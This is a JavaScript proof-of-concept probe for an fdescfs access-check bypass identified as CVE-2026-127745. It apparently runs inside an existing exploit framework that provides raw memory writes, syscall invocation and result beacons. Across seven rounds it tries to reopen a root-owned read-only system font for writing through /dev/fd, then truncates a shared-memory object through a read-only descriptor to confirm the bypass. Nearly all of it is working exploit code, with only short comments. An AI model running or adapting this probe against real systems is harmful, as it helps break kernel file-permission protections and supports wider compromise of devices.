// probe222 — fdescfs access-check bypass (CVE-2026-127745), non-destructive.
//
// Advisory: fdescfs "did not implement access checks for its files, and did not
// verify that a descriptor was open for writing before changing the size".
//
// Part A (r0-r2): open a root-owned, read-only system font O_RDONLY, then try
//   to reopen it O_WRONLY / O_RDWR through /dev/fd/N.  Nothing is written and
//   the file is not truncated, so the test cannot damage it.
//
// Part B (r3-r6): get a writable object we own with SHM_ANON (shm_open name
//   pointer == 1; the plain "/name" form failed in probe221), then truncate it
//   through a read-only /dev/fd handle and read the size back.
const p222_SYS_OPEN = 5;
const p222_SYS_WRITE = 4;
const p222_SYS_LSEEK = 478;
const p222_SYS_TRUNCATE = 479;
const p222_SYS_FTRUNCATE = 480;
const p222_SYS_SHM_OPEN = 482;

const p222_O_RDONLY = 0;
const p222_O_WRONLY = 1;
const p222_O_RDWR = 2;
const p222_O_CREAT = 0x200;
const p222_SHM_ANON = 1;

globalThis.POC_ROUNDS = 7;
globalThis.POC_QUIET = false;

const p222_FONT = '/RY4BD8rpuW/common/font/SST-Roman.otf';

let p222_font_path = 0;
let p222_data = 0;
let p222_font_fd = -1;
let p222_shm_fd = -1;
let p222_ro_fd = -1;

function p222_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}

function p222_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}

function poc_prepare() {
  p222_font_path = p222_str(p222_FONT);
  p222_data = malloc(0x100);
  for (let i = 0; i < 0x100; i++) write8(p222_data + i, 0x41 + (i & 0x1f));
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p222_SYS_OPEN, address: T.syscall_wrapper, args: [p222_font_path, p222_O_RDONLY], tag: 'font_ro' },
    ];
  }

  if (round === 1) {
    p222_font_fd = p222_prev(1);
    const n = p222_font_fd === null || p222_font_fd < 0 ? 0 : p222_font_fd;
    const p1 = p222_str('/dev/fd/' + String(n));
    return [
      { rax: p222_SYS_OPEN, address: T.syscall_wrapper, args: [p1, p222_O_WRONLY], tag: 'font_via_devfd_w' },
      { rax: p222_SYS_OPEN, address: T.syscall_wrapper, args: [p1, p222_O_RDWR], tag: 'font_via_devfd_rw' },
    ];
  }

  if (round === 2) {
    const w = p222_prev(1);
    const rw = p222_prev(2);
    beacon('P222_FONT', `fd=${p222_font_fd}|devfd_w=${w === null ? 'null' : w}|devfd_rw=${rw === null ? 'null' : rw}`);
    return [];
  }

  if (round === 3) {
    return [
      { rax: p222_SYS_SHM_OPEN, address: T.syscall_wrapper, args: [p222_SHM_ANON, p222_O_CREAT | p222_O_RDWR, 0x180], tag: 'shm_anon' },
    ];
  }

  if (round === 4) {
    p222_shm_fd = p222_prev(1);
    const f = p222_shm_fd === null || p222_shm_fd < 0 ? -1 : p222_shm_fd;
    beacon('P222_SHM', `fd=${f}`);
    if (f < 0) return [];
    return [
      { rax: p222_SYS_FTRUNCATE, address: T.syscall_wrapper, args: [f, 0x100], tag: 'ftruncate' },
      { rax: p222_SYS_WRITE, address: T.syscall_wrapper, args: [f, p222_data, 0x100], tag: 'write' },
      { rax: p222_SYS_OPEN, address: T.syscall_wrapper, args: [p222_str('/dev/fd/' + String(f)), p222_O_RDONLY], tag: 'reopen_ro' },
    ];
  }

  if (round === 5) {
    const ro = p222_prev(3);
    p222_ro_fd = ro === null ? -1 : ro;
    beacon('P222_REOPEN', `ro_fd=${p222_ro_fd}`);
    if (p222_ro_fd < 0) return [];
    return [
      { rax: p222_SYS_TRUNCATE, address: T.syscall_wrapper, args: [p222_str('/dev/fd/' + String(p222_ro_fd)), 0x40], tag: 'trunc_devfd' },
    ];
  }

  const tr = p222_prev(1);
  const n = p222_ro_fd < 0 ? 0 : p222_ro_fd;
  return [
    { rax: p222_SYS_LSEEK, address: T.syscall_wrapper, args: [n, 0, 2], tag: 'size' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 7;
}

function poc_finish() {
  const size = p222_prev(1);
  beacon('P222', `size=${size === null ? 'null' : size}|64=bypass,256=no_bypass`);
}
